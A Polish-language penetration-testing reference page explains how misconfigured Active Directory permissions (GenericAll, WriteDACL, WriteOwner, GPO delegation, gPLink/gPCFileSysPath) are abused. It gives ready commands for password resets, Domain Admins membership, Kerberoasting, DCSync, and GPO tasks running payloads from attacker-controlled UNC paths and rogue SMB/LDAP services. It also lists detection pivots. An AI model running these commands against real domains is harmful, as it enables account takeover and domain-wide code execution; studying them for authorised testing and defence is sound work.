# <span class="translation-source-anchor" id="abusing-active-directory-aclsaces"></span>Nadużywanie list ACL/ACE w Active Directory

{{#include ../../../banners/hacktricks-training.md}}

**Ta strona zawiera głównie podsumowanie technik opisanych w** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces) **i** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)**. Więcej informacji można znaleźć w oryginalnych artykułach.**<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

## BadSuccessor


{{#ref}}
BadSuccessor.md
{{#endref}}

Informacje o nadużywaniu list ACL usuniętych obiektów i przywracaniu kont znajdziesz w artykule [Przywracanie obiektów z kosza usługi AD](../privileged-groups-and-token-privileges.md#reanimating-a-deleted-account-through-delegated-acls).

## <span class="translation-source-anchor" id="genericall-rights-on-user"></span>**Uprawnienia GenericAll do użytkownika**

To uprawnienie daje atakującemu pełną kontrolę nad kontem docelowego użytkownika. Po potwierdzeniu uprawnień `GenericAll` za pomocą polecenia `Get-ObjectAcl` atakujący może:

- **Zmiana hasła użytkownika docelowego**: używając `net user <username> <password> /domain`, atakujący może zresetować hasło użytkownika.
- W systemie Linux można zrobić to samo za pośrednictwem SAMR, używając polecenia Samba `net rpc`:<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Reset target user's password over SAMR from Linux
net rpc password <samAccountName> '<NewPass>' -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

- **Jeśli konto jest wyłączone, usuń flagę UAC**: `GenericAll` umożliwia edycję atrybutu `userAccountControl`. W systemie Linux BloodyAD może usunąć flagę `ACCOUNTDISABLE`:<sup>[[8]](#references)[[10]](#references)</sup>

```bash
bloodyAD --host <dc_fqdn> -d <domain> -u <user> -p '<pass>' remove uac <samAccountName> -f ACCOUNTDISABLE
```

- **Ukierunkowany atak Kerberoasting**: Przypisz nazwę SPN do konta użytkownika, aby umożliwić atak Kerberoasting, a następnie użyj Rubeus i targetedKerberoast.py do wyodrębnienia skrótów biletów przyznających bilety (TGT) i podjęcia próby ich złamania.

```bash
Set-DomainObject -Credential $creds -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}
.\Rubeus.exe kerberoast /user:<username> /nowrap
Set-DomainObject -Credential $creds -Identity <username> -Clear serviceprincipalname -Verbose
```

- **Ukierunkowany atak ASREPRoasting**: Wyłącz wstępne uwierzytelnianie użytkownika, narażając jego konto na atak ASREPRoasting.

```bash
Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
```

- **Poświadczenia Shadow / łącze poświadczeń klucza**: mając uprawnienia `GenericAll` do użytkownika, można dodać poświadczenie oparte na certyfikacie i uwierzytelniać się jako ten użytkownik bez zmiany jego hasła. Zobacz:

{{#ref}}
shadow-credentials.md
{{#endref}}

## <span class="translation-source-anchor" id="genericall-rights-on-group"></span>**Uprawnienia GenericAll do grupy**

To uprawnienie pozwala atakującemu manipulować członkostwem w grupie, jeśli ma uprawnienia `GenericAll` do grupy takiej jak `Domain Admins`. Po ustaleniu nazwy wyróżniającej grupy za pomocą `Get-NetGroup` atakujący może:

- **Dodanie siebie do grupy Domain Admins**: Można to zrobić za pomocą bezpośrednich poleceń lub modułów takich jak Active Directory albo PowerSploit.

```bash
net group "domain admins" spotless /add /domain
Add-ADGroupMember -Identity "domain admins" -Members spotless
Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"
```

- W systemie Linux można także użyć BloodyAD, aby dodać siebie do dowolnych grup, jeśli ma się do nich uprawnienia GenericAll/Write dotyczące członkostwa. Jeśli grupa docelowa jest zagnieżdżona w grupie „Remote Management Users”, natychmiast uzyskasz dostęp WinRM do hostów korzystających z tej grupy:<sup>[[8]](#references)</sup>

```bash
# Linux tooling example (BloodyAD) to add yourself to a target group
bloodyAD --host <dc-fqdn> -d <domain> -u <user> -p '<pass>' add groupMember "<Target Group>" <user>

# If the target group is member of "Remote Management Users", WinRM becomes available
netexec winrm <dc-fqdn> -u <user> -p '<pass>'
```

## <span class="translation-source-anchor" id="genericall--genericwrite--write-on-computeruser"></span>**Uprawnienia GenericAll / GenericWrite / Write do komputera/użytkownika**

Posiadanie tych uprawnień do obiektu komputera lub konta użytkownika umożliwia:

- **Ograniczone delegowanie oparte na zasobach Kerberos**: Umożliwia przejęcie obiektu komputera.
- **Poświadczenia Shadow**: Użyj tej techniki, aby podszyć się pod konto komputera lub użytkownika, wykorzystując uprawnienia do tworzenia poświadczeń Shadow.

## <span class="translation-source-anchor" id="moving-an-object-into-inherited-ou-permissions"></span>Przeniesienie obiektu do OU z uprawnieniami dziedziczonymi

Ścieżka ataku może łączyć **uprawnienia do przenoszenia konta** z **uprawnieniami do zapisu dziedziczonymi z docelowej jednostki OU**, nawet jeśli żaden z podmiotów nie może początkowo modyfikować wrażliwych atrybutów konta. Sprawdź uprawnienia do przenoszenia obiektu źródłowego oraz uprawnienie `CreateChild` w miejscu docelowym, przenieś obiekt, a następnie ponownie sprawdź jego efektywną listę DACL. Na przykład polecenie `Set-DomainObjectDN -Identity <user> -DestinationDN 'OU=<destination>,DC=<domain>,DC=<tld>'` w powerview.py przenosi użytkownika; kontrolowana grupa z odziedziczonym uprawnieniem `GenericWrite` do tej jednostki OU może następnie dodać [poświadczenie typu shadow](shadow-credentials.md). Samo przeniesienie nie tworzy odziedziczonego uprawnienia.<sup>[[18]](#references)</sup>

Jeśli masz uprawnienie `GenericAll` do jednostki OU, ale brak odpowiedniej odziedziczonej listy ACE, `bloodyAD --host <dc> -d <domain> -k add genericAll 'OU=<destination>,DC=<domain>,DC=<tld>' <controlled-user>` może dodać ją dla obiektów potomnych. Sprawdź osobno konto docelowe: **dziedziczenie jest wyłączone dla kont chronionych przez AdminSDHolder**, więc lista ACE jednostki OU może obejmować zwykłych użytkowników, ale nie zadziałać w przypadku użytkownika chronionego. Zobacz [AdminSDHolder i SDProp](../privileged-groups-and-token-privileges.md#adminsdholder-group).<sup>[[18]](#references)</sup>

Osobna ścieżka nadużycia jest możliwa, gdy uprzywilejowany skrypt zaplanowanego czyszczenia wybiera jednostki OU na podstawie list ACE, na które wpływ ma atakujący, a następnie uruchamia polecenia `Set-ADObject -Clear adminCount` **oraz** `$acl.SetAccessRuleProtection($False, $False)` dla ich obiektów potomnych. Jeśli możesz modyfikować listę DACL jednostki OU, przyznaj grupie sprawdzanej przez skrypt wymaganą listę ACE z uprawnieniem `ExtendedRight` lub `GenericAll`; osobno sprawdź, czy możesz wywołać zadanie. Uprzywilejowane zadanie może następnie ponownie włączyć dziedziczenie na wcześniej chronionym koncie, umożliwiając zastosowanie listy ACE jednostki OU. Sprawdź dokładny skrypt, uprawnienie do wyzwolenia zadania oraz wynikową listę DACL; samo wyczyszczenie `adminCount` nie włącza ponownie dziedziczenia, a SDProp może ponownie objąć ochroną konta pozostające w chronionych grupach.<sup>[[18]](#references)</sup>

## <span class="translation-source-anchor" id="writeproperty-on-group"></span>**WriteProperty dla grupy**

Jeśli użytkownik ma uprawnienie `WriteProperty` dla wszystkich obiektów określonej grupy (np. `Domain Admins`), może:

- **Dodanie siebie do grupy Domain Admins**: Można to osiągnąć, łącząc polecenia `net user` i `Add-NetGroupUser`; metoda ta umożliwia eskalację uprawnień w domenie.

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="self-self-membership-on-group"></span>**Self (członkostwo własne) w grupie**

To uprawnienie pozwala atakującym dodawać się do określonych grup, takich jak `Domain Admins`, za pomocą poleceń bezpośrednio modyfikujących członkostwo grupy. Poniższa sekwencja poleceń umożliwia dodanie siebie do grupy:

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="writeproperty-self-membership"></span>**WriteProperty (członkostwo własne)**

Podobne uprawnienie pozwala atakującym bezpośrednio dodawać się do grup przez modyfikowanie właściwości grup, jeśli mają do nich uprawnienie `WriteProperty`. Sprawdzenie i wykorzystanie tego uprawnienia odbywa się za pomocą:

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
net group "domain admins" spotless /add /domain
```

## <span class="translation-source-anchor" id="forcechangepassword"></span>**Wymuś zmianę hasła**

Posiadanie uprawnienia `ExtendedRight` dla użytkownika w zakresie `User-Force-Change-Password` pozwala resetować hasła bez znajomości bieżącego hasła. To uprawnienie można sprawdzić i wykorzystać za pomocą programu PowerShell lub innych narzędzi wiersza poleceń. Dostępnych jest kilka metod resetowania hasła użytkownika, w tym sesje interaktywne i polecenia jednowierszowe do środowisk nieinteraktywnych. Polecenia obejmują zarówno proste wywołania PowerShell, jak i użycie narzędzia `rpcclient` w systemie Linux, co pokazuje różnorodność wektorów ataku.

```bash
Get-ObjectAcl -SamAccountName delegate -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainUserPassword -Identity delegate -Verbose
Set-DomainUserPassword -Identity delegate -AccountPassword (ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose
```

```bash
rpcclient -U KnownUsername 10.10.10.192
> setuserinfo2 UsernameChange 23 'ComplexP4ssw0rd!'
```

## <span class="translation-source-anchor" id="writeowner-on-group"></span>**WriteOwner dla grupy**

Jeśli atakujący stwierdzi, że ma uprawnienie `WriteOwner` do grupy, może zmienić jej właściciela na siebie. Ma to szczególne znaczenie, gdy daną grupą jest `Domain Admins`, ponieważ zmiana właściciela umożliwia szerszą kontrolę nad atrybutami i członkostwem grupy. Proces polega na zidentyfikowaniu właściwego obiektu za pomocą `Get-ObjectAcl`, a następnie użyciu `Set-DomainObjectOwner` do zmiany właściciela, według identyfikatora SID lub nazwy.

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainObjectOwner -Identity S-1-5-21-2552734371-813931464-1050690807-512 -OwnerIdentity "spotless" -Verbose
Set-DomainObjectOwner -Identity Herman -OwnerIdentity nico
```

## <span class="translation-source-anchor" id="genericwrite-on-user"></span>**GenericWrite w obiekcie User**

To uprawnienie pozwala atakującemu modyfikować właściwości użytkownika. W szczególności dostęp `GenericWrite` umożliwia atakującemu zmianę ścieżki skryptu logowania użytkownika tak, aby podczas logowania uruchamiał się złośliwy skrypt. Osiąga się to za pomocą polecenia `Set-ADObject`, które aktualizuje właściwość `scriptpath` docelowego użytkownika, wskazując na skrypt atakującego.

```bash
Set-ADObject -SamAccountName delegate -PropertyName scriptpath -PropertyValue "\\10.0.0.5\totallyLegitScript.ps1"
```

Wystarczający może być węższy ACE `WriteProperty` ograniczony do atrybutu [`scriptPath` użytkownika](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-ada3/c640630e-23ff-44e7-886f-16df9574039e); uprawnienie `GenericWrite` nie jest wymagane. Połącz to uprawnienie do atrybutu z zapisywalnym skryptem w drzewie `SYSVOL\<domain>\scripts` lub `NETLOGON` domeny, a następnie oceń, czy docelowy użytkownik prawdopodobnie zaloguje się i uzyska dostęp do skryptu. Skrypt działa podczas logowania w kontekście tego użytkownika. Osobno sprawdź efektywne listy ACL w AD oraz uprawnienia do plików i udziałów; sam pasujący ACE typu Allow lub zapisywalny katalog nie potwierdza kompletnej ścieżki.

## <span class="translation-source-anchor" id="genericwrite-on-group"></span>**GenericWrite w obiekcie Group**

To uprawnienie pozwala atakującym manipulować członkostwem w grupie, na przykład dodawać do niej siebie lub innych użytkowników. Proces obejmuje utworzenie obiektu poświadczeń, użycie go do dodawania lub usuwania użytkowników z grupy oraz sprawdzenie zmian członkostwa za pomocą poleceń PowerShell.

```bash
$pwd = ConvertTo-SecureString 'JustAWeirdPwd!$' -AsPlainText -Force
$creds = New-Object System.Management.Automation.PSCredential('DOMAIN\username', $pwd)
Add-DomainGroupMember -Credential $creds -Identity 'Group Name' -Members 'username' -Verbose
Get-DomainGroupMember -Identity "Group Name" | Select MemberName
Remove-DomainGroupMember -Credential $creds -Identity "Group Name" -Members 'username' -Verbose
```

- W systemie Linux Samba `net` może dodawać lub usuwać członków, jeśli masz uprawnienie `GenericWrite` do grupy (przydatne, gdy PowerShell/RSAT są niedostępne):<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Add yourself to the target group via SAMR
net rpc group addmem "<Group Name>" <user> -U <domain>/<user>%'<pass>' -S <dc_fqdn>
# Verify current members
net rpc group members "<Group Name>" -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

## **WriteDACL + WriteOwner**

Posiadanie obiektu AD oraz uprawnienia `WriteDACL` do niego umożliwia atakującemu nadanie sobie uprawnienia `GenericAll` do tego obiektu. Można to osiągnąć przez manipulację ADSI, uzyskując pełną kontrolę nad obiektem oraz możliwość modyfikowania jego członkostwa w grupach. Mimo to podczas próby wykorzystania tych uprawnień za pomocą poleceń cmdlet `Set-Acl` / `Get-Acl` modułu Active Directory występują ograniczenia.<sup>[[4]](#references)[[7]](#references)</sup>

```bash
$ADSI = [ADSI]"LDAP://CN=test,CN=Users,DC=offense,DC=local"
$IdentityReference = (New-Object System.Security.Principal.NTAccount("spotless")).Translate([System.Security.Principal.SecurityIdentifier])
$ACE = New-Object System.DirectoryServices.ActiveDirectoryAccessRule $IdentityReference,"GenericAll","Allow"
$ADSI.psbase.ObjectSecurity.SetAccessRule($ACE)
$ADSI.psbase.commitchanges()
```

### <span class="translation-source-anchor" id="writedaclwriteowner-quick-takeover-powerview"></span>Szybkie przejęcie WriteDACL/WriteOwner (PowerView)

Jeśli masz uprawnienia `WriteOwner` i `WriteDacl` do konta użytkownika lub usługi, możesz przejąć nad nim pełną kontrolę i zresetować jego hasło za pomocą PowerView bez znajomości dotychczasowego hasła:

```powershell
# Load PowerView
. .\PowerView.ps1

# Grant yourself full control over the target object (adds GenericAll in the DACL)
Add-DomainObjectAcl -Rights All -TargetIdentity <TargetUserOrDN> -PrincipalIdentity <YouOrYourGroup> -Verbose

# Set a new password for the target principal
$cred = ConvertTo-SecureString 'P@ssw0rd!2025#' -AsPlainText -Force
Set-DomainUserPassword -Identity <TargetUser> -AccountPassword $cred -Verbose
```

Notes:
- Jeśli masz tylko uprawnienie `WriteOwner`, być może najpierw trzeba zmienić właściciela na siebie:

```powershell
Set-DomainObjectOwner -Identity <TargetUser> -OwnerIdentity <You>
```

- Po zresetowaniu hasła sprawdź dostęp za pomocą dowolnego protokołu (SMB/LDAP/RDP/WinRM).

## <span class="translation-source-anchor" id="replication-on-the-domain-dcsync"></span>**Replikacja w domenie (DCSync)**

Atak DCSync wykorzystuje określone uprawnienia replikacji w domenie, aby podszyć się pod kontroler domeny i synchronizować dane, w tym poświadczenia użytkowników. Ta potężna technika wymaga uprawnień takich jak `DS-Replication-Get-Changes`, umożliwiając atakującym wyodrębnianie poufnych informacji ze środowiska AD bez bezpośredniego dostępu do kontrolera domeny.<sup>[[5]](#references)</sup> [**Dowiedz się więcej o ataku DCSync tutaj.**](../dcsync.md)

## Delegowanie GPO <a href="#gpo-delegation" id="gpo-delegation"></a>

### <span class="translation-source-anchor" id="gpo-delegation-1"></span>Delegowanie GPO

Delegowany dostęp do zarządzania obiektami zasad grupy (GPO) może stwarzać poważne zagrożenia dla bezpieczeństwa. Jeśli na przykład użytkownik taki jak `offense\spotless` otrzyma delegowane uprawnienia do zarządzania GPO, może uzyskać uprawnienia takie jak **WriteProperty**, **WriteDacl** i **WriteOwner**. Uprawnienia te można wykorzystać do złośliwych celów, co można wykryć za pomocą PowerView: `bash Get-ObjectAcl -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-gpo-permissions"></span>Wyliczanie uprawnień GPO

Aby wykryć błędnie skonfigurowane GPO, można połączyć ze sobą polecenia cmdlet z PowerSploit. Pozwala to znaleźć GPO, którymi określony użytkownik może zarządzać: `powershell Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`

**Komputery, do których zastosowano daną zasadę**: Można ustalić, do których komputerów ma zastosowanie określone GPO, co pomaga zrozumieć potencjalny zakres skutków. `powershell Get-NetOU -GUID "{DDC640FF-634A-4442-BC2E-C05EED132F0C}" | % {Get-NetComputer -ADSpath $_}`

**Zasady zastosowane do danego komputera**: Aby sprawdzić, jakie zasady zastosowano do konkretnego komputera, można użyć poleceń takich jak `Get-DomainGPO`.

**Jednostki organizacyjne, do których zastosowano daną zasadę**: Jednostki organizacyjne (OU), na które wpływa dana zasada, można zidentyfikować za pomocą `Get-DomainOU`.

Do wyliczania GPO i wyszukiwania w nich problemów można również użyć narzędzia [**GPOHound**](https://github.com/cogiceo/GPOHound).

### <span class="translation-source-anchor" id="abuse-gpo---new-gpoimmediatetask"></span>Wykorzystanie GPO — New-GPOImmediateTask

Błędnie skonfigurowane GPO można wykorzystać do wykonywania kodu, na przykład tworząc natychmiastowe zaplanowane zadanie. Można w ten sposób dodać użytkownika do lokalnej grupy administratorów na zaatakowanych komputerach, znacznie zwiększając jego uprawnienia:

```bash
New-GPOImmediateTask -TaskName evilTask -Command cmd -CommandArguments "/c net localgroup administrators spotless /add" -GPODisplayName "Misconfigured Policy" -Verbose -Force
```

### <span class="translation-source-anchor" id="grouppolicy-module---abuse-gpo"></span>Moduł GroupPolicy — wykorzystanie GPO

Zainstalowany moduł GroupPolicy umożliwia tworzenie i łączenie nowych GPO oraz ustawianie preferencji, takich jak wartości rejestru, w celu uruchamiania backdoorów na zaatakowanych komputerach. Ta metoda wymaga zaktualizowania GPO i zalogowania się użytkownika na komputerze, aby kod został wykonany:

```bash
New-GPO -Name "Evil GPO" | New-GPLink -Target "OU=Workstations,DC=dev,DC=domain,DC=io"
Set-GPPrefRegistryValue -Name "Evil GPO" -Context Computer -Action Create -Key "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" -ValueName "Updater" -Value "%COMSPEC% /b /c start /b /min \\dc-2\software\pivot.exe" -Type ExpandString
```

### <span class="translation-source-anchor" id="sharpgpoabuse---abuse-gpo"></span>SharpGPOAbuse — wykorzystanie GPO

SharpGPOAbuse umożliwia wykorzystanie istniejących GPO przez dodawanie zadań lub modyfikowanie ustawień bez konieczności tworzenia nowych GPO. To narzędzie wymaga modyfikacji istniejących GPO albo użycia narzędzi RSAT do utworzenia nowych przed zastosowaniem zmian:

```bash
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Install Updates" --Author NT AUTHORITY\SYSTEM --Command "cmd.exe" --Arguments "/c \\dc-2\software\pivot.exe" --GPOName "PowerShell Logging"
```

### <span class="translation-source-anchor" id="force-policy-update"></span>Wymuszanie aktualizacji zasad

Aktualizacje GPO są zazwyczaj przeprowadzane co około 90 minut. Aby przyspieszyć ten proces, zwłaszcza po wprowadzeniu zmian, można użyć na komputerze docelowym polecenia `gpupdate /force`, by wymusić natychmiastową aktualizację zasad. Polecenie to gwarantuje zastosowanie wszelkich zmian w GPO bez oczekiwania na kolejny automatyczny cykl aktualizacji.

### <span class="translation-source-anchor" id="under-the-hood"></span>Jak to działa

Po sprawdzeniu zaplanowanych zadań dla danego GPO, takiego jak `Misconfigured Policy`, można potwierdzić dodanie zadań, takich jak `evilTask`. Zadania te są tworzone za pomocą skryptów lub narzędzi wiersza poleceń w celu modyfikacji zachowania systemu lub eskalacji uprawnień.

Struktura zadania, przedstawiona w pliku konfiguracyjnym XML wygenerowanym przez `New-GPOImmediateTask`, określa szczegóły zaplanowanego zadania — w tym polecenie do wykonania i jego wyzwalacze. Ten plik pokazuje, jak definiuje się zaplanowane zadania i zarządza nimi w ramach GPO, zapewniając metodę wykonywania dowolnych poleceń lub skryptów w ramach egzekwowania zasad.

### <span class="translation-source-anchor" id="users-and-groups"></span>Użytkownicy i grupy

GPO umożliwiają również manipulowanie członkostwem użytkowników i grup w systemach docelowych. Edytując bezpośrednio pliki zasad Users and Groups, atakujący mogą dodawać użytkowników do uprzywilejowanych grup, takich jak lokalna grupa `administrators`. Jest to możliwe dzięki delegowaniu uprawnień do zarządzania GPO, które pozwala modyfikować pliki zasad, aby dodawać nowych użytkowników lub zmieniać członkostwo w grupach.

Plik konfiguracji XML dla Users and Groups określa sposób wprowadzania tych zmian. Dodając wpisy do tego pliku, można nadać określonym użytkownikom podwyższone uprawnienia w systemach objętych zasadami. Ta metoda umożliwia bezpośrednie podniesienie uprawnień przez manipulowanie GPO.

W przypadku ustawień zabezpieczeń, takich jak członkostwo w grupach lokalnych i prawa użytkowników, sprawdź również zastosowany szablon GPO pod adresem `Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf` oraz listę ACL katalogu `SecEdit`. Katalog lub plik z prawami zapisu to wskazówka do dalszej analizy: o tym, czy zmiana może zostać zastosowana, nadal decydują efektywne uprawnienia dostępu do udziału SYSVOL, wpisy ACL odmawiające dostępu i dziedziczone, uprawnienia kontenera zasad grupy, zakres zasad oraz odświeżanie po stronie klienta. Samo członkostwo w grupie o nazwie „GPO Managers” nie oznacza uprawnień do edycji. [Firma Microsoft opisuje ścieżkę tego szablonu oraz rozdzielenie kontenera zasad grupy od szablonu.](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gpsb/a600273b-75fc-4ce7-a1a3-ae221e102e91)

Można również rozważyć inne metody wykonywania kodu lub utrzymywania trwałego dostępu, takie jak wykorzystywanie skryptów logowania i wylogowywania, modyfikowanie kluczy rejestru uruchamianych automatycznie, instalowanie oprogramowania za pomocą plików .msi czy edytowanie konfiguracji usług. Techniki te oferują różne sposoby utrzymywania dostępu i kontrolowania systemów docelowych poprzez nadużywanie GPO.

### <span class="translation-source-anchor" id="redirecting-gpcgpt-retrieval-to-authenticated-rogue-services"></span>Przekierowanie pobierania GPC/GPT do uwierzytelnionych nieautoryzowanych usług

GPO składa się z **kontenera zasad grupy (GPC)** LDAP zawierającego metadane oraz hostowanego przez SMB **szablonu zasad grupy (GPT)** z plikami zasad. Podczas odświeżania klient postępuje zgodnie z `gPLink` kontenera, odczytuje wskazany GPC i jego `gPCFileSysPath`, a następnie pobiera GPT ze wskazanej ścieżki UNC. W rezultacie dostęp z prawami zapisu do samego GPC albo do `gPLink` jednostki OU, witryny lub domeny można wykorzystać do wymuszenia przetwarzania zasad z podwyższonymi uprawnieniami.<sup>[[12]](#references)[[13]](#references)[[14]](#references)[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gpcfilesyspath-poisoning-with-gpoddity"></span>Zatruwanie `gPCFileSysPath` za pomocą GPOddity

Jeśli kontrolowany podmiot zabezpieczeń może zapisywać docelowy GPC (bezpośrednio lub przez **przekaźnik NTLM do LDAP**), zastąp `gPCFileSysPath` ścieżką UNC hostowaną przez atakującego. [GPOddity](https://github.com/synacktiv/GPOddity) automatyzuje zmianę LDAP i udostępnia złośliwy GPT zawierający pliki zasad oparte na modułach lub zadanie natychmiastowe, które klient zasad grupy wykonuje jako `NT AUTHORITY\SYSTEM`.<sup>[[12]](#references)[[15]](#references)[[16]](#references)</sup>

Anonimowy udział SMB lub taki, który nie wymaga poświadczeń, nie wystarczy w aktualnych klientach Windows: mechanizm SMB Secure Negotiate wymaga potwierdzenia pomyślnego uwierzytelnienia, więc nieautoryzowana usługa musi zweryfikować tożsamość domenową, wyprowadzić klucz sesji SMB i prawidłowo podpisywać odpowiedzi. W trybie wbudowanym skonfiguruj GPOddity, podając kontrolowane konto komputera i jego klucz usługi, a następnie wybierz ładunek po stronie komputera lub użytkownika w sekcji `[COMMANDS]`.<sup>[[15]](#references)[[16]](#references)</sup>

```ini
[SMB]
smb-mode=embedded
smb-machine=SCAPY$
smb-ip=<attacker_ip>
smb-nt=<machine_nt_hash>
smb-share=gpoddity
smb-iface=eth0
```

```bash
python3 gpoddity.py --config config.ini -v
```

**Przypadek brzegowy GPO użytkownika:** po aktualizacji MS16-072 system Windows nadal tworzy dwie sesje SMB2 w **tym samym połączeniu TCP**: sesja użytkownika odczytuje `GPT.INI`, a następnie sesja konta komputera odczytuje efektywną konfigurację, na przykład `ScheduledTasks.xml`. Dlatego nieautoryzowany serwer musi indeksować stan uwierzytelnienia, klucze sesji i klucze podpisywania według identyfikatora SMB2 `SessionId`, a nie tylko gniazda. Osadzony w GPOddity/OUned fork Scapy realizuje to za pomocą `SMBStreamSocketMultiplexing` oraz obsługującego multipleksowanie obiektu `SMBServer`; serwery Impacket/Scapy obsługujące tylko jedną sesję w przeciwnym razie używają niewłaściwego stanu podpisywania i nie działają w przypadku zasad użytkownika.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gplink-poisoning-with-ouned"></span>Zatruwanie `gPLink` za pomocą OUned

Mając uprawnienie `WriteGPLink`, `GenericWrite` lub równoważną kontrolę nad jednostką OU, witryną lub domeną, atakujący może dodać łącze, którego DN GPC jest obsługiwany przez kontrolowany przez niego host LDAP. Ten mechanizm został pierwotnie przedstawiony przez Petrosa Koutroumpisa; [OUned](https://github.com/synacktiv/OUned) automatyzuje zapis LDAP i łańcuch złośliwego GPC/GPT.<sup>[[13]](#references)[[14]](#references)[[17]](#references)</sup>

```text
[LDAP://cn={7B7D6B23-26F8-4E4B-AF23-F9B9005167F6},cn=policies,cn=system,DC=attacker,DC=corp,DC=com;0]
```

Ofiara najpierw uwierzytelnia się w fałszywej usłudze LDAP i otrzymuje obiekt GPC, którego `gPCFileSysPath` wskazuje na fałszywą usługę SMB; następnie uwierzytelnia się w SMB i stosuje dostarczony obiekt GPT. OUned potrzebuje zatem konta z SPN LDAP, konta komputera z SPN HOST dla SMB (to samo konto komputera może spełniać oba wymagania) oraz rozpoznawania DNS lub przekierowania zwrotnego, które kieruje porty 389 i 445 do hosta operatora.<sup>[[15]](#references)[[17]](#references)</sup>

```bash
python3 OUned.py --config config.ini -v
```

Wbudowany serwer LDAP oparty na Scapy w OUned weryfikuje Kerberos/SPNEGO za pomocą rzeczywistego klucza kontrolowanej usługi i udostępnia dowolne dane GPC z JSON. Pusty klucz JSON odwzorowuje rootDSE, prefiksy `base64:` oznaczają wartości binarne, a serwer obsługuje operacje dodawania/usuwania/modyfikowania/wyszukiwania oraz wyszukiwania `BASE`, `LEVEL` i `SUBTREE`; może negocjować brak ochrony, integralność lub poufność. Dzięki temu usługę można ponownie wykorzystać, gdy inny składnik systemu Windows podąża za referencją LDAP kontrolowaną przez atakującego, ale wymaga uwierzytelnionego LDAP.<sup>[[15]](#references)</sup>

Nie zakładaj, że zsynchronizowanie hasła konta z atrapą domeny odtworzy każdy klucz Kerberos: RC4 jest wyprowadzany z hasła, natomiast funkcja AES string-to-key wykorzystuje również sól pochodzącą z nazwy hosta/domeny podmiotu. Przekazanie rzeczywistego klucza AES konta do `KerberosSSP` pozwala uniknąć wymuszania RC4 poprzez wykrywalną zmianę atrybutu konta komputera `msDS-SupportedEncryptionTypes`, który można modyfikować samodzielnie.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-pivots"></span>Punkty korelacji dla wykrywania

Koreluj zmiany atrybutów `gPCFileSysPath` lub `gPLink` ze zmianami wersji GPO oraz nowymi plikami XML zadań natychmiastowych/zaplanowanych. Zbadaj odwołania do nieoczekiwanych kontekstów nazewniczych, hosty UNC spoza zatwierdzonego zestawu DC/SYSVOL, rekordy DNS przekierowujące nazwy kont komputerów, bilety usług LDAP/CIFS dla nietypowych kont komputerów, oraz zmiany atrybutu `msDS-SupportedEncryptionTypes`, które włączają RC4.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="cross-domain-site-gpo-linking-from-a-child-dc"></span>Łączenie GPO witryny między domenami z podrzędnego kontrolera domeny

Obiekty witryn AD znajdują się w obejmującym cały las kontekście nazewniczym Configuration, a nie w jednostce organizacyjnej domeny. Jeśli kontrolujesz **SYSTEM na zapisywalnym kontrolerze domeny podrzędnej**, możesz zmodyfikować atrybut `gPLink` witryny za pośrednictwem lokalnej repliki Configuration tego kontrolera. GPO przechowywane w domenie podrzędnej może wówczas objąć komputery z innych domen należące do tej witryny, w tym kontroler domeny głównej. Nie wymaga to wstrzykiwania identyfikatorów SID przez relację zaufania. Różni się to od posiadania delegowanego ACE `WriteGPLink` dla witryny: sam token administratora domeny podrzędnej nie zapewnia wymaganego kontekstu zabezpieczeń.<sup>[[19]](#references)[[20]](#references)</sup>

Ustal witrynę docelowego kontrolera domeny za pomocą `Get-ADDomainController -Filter * -Server root.example | Select-Object HostName,Site`.<sup>[[23]](#references)</sup> Przygotuj GPO domeny podrzędnej z działaniem po stronie **komputera** , takim jak opisane [powyżej](#abuse-gpo---new-gpoimmediatetask) zadanie natychmiastowe. GroupPolicyBackdoor może wstrzyknąć zadanie z filtrem nazwy komputera, ograniczając listę hostów w witrynie, na których zostanie ono uruchomione.<sup>[[20]](#references)[[22]](#references)</sup> Upewnij się, że komputer docelowy ma uprawnienia **Odczyt** i **Zastosuj zasady grupy** dla GPO domeny podrzędnej oraz może uzyskać dostęp do jego GPC/GPT przez LDAP i SMB.<sup>[[20]](#references)[[24]](#references)</sup>

